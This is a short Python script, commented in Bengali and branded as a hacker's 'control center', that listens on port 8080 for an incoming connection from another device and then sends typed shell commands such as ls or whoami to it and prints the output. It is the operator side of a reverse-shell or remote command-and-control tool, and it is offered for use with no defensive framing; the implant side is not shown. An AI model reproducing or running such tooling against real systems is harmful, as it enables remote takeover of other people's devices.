import socket

# সার্ভার সেটআপ
server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server.bind(('0.0.0.0', 8080)) # এটা তোমার সব নেটওয়ার্ক ইন্টারফেস ওপেন রাখবে
server.listen(1)

print("🔥 SHIHAB HAKER BD - কন্ট্রোল সেন্টার চালু হয়েছে... 🔥")
print("[*] অন্য ডিভাইসের কানেকশনের জন্য অপেক্ষা করছি...")

# কানেকশন রিসিভ করা
conn, addr = server.accept()
print(f"[!] ডিভাইস কানেক্ট হয়েছে: {addr}")

while True:
    # কমান্ড ইনপুট দেওয়া (যেমন: ls, whoami)
    cmd = input("Command >> ")
    if cmd.lower() == 'exit':
        conn.send(b'exit')
        break
    
    conn.send(cmd.encode())
    result = conn.recv(4096).decode()
    print(result)

conn.close()
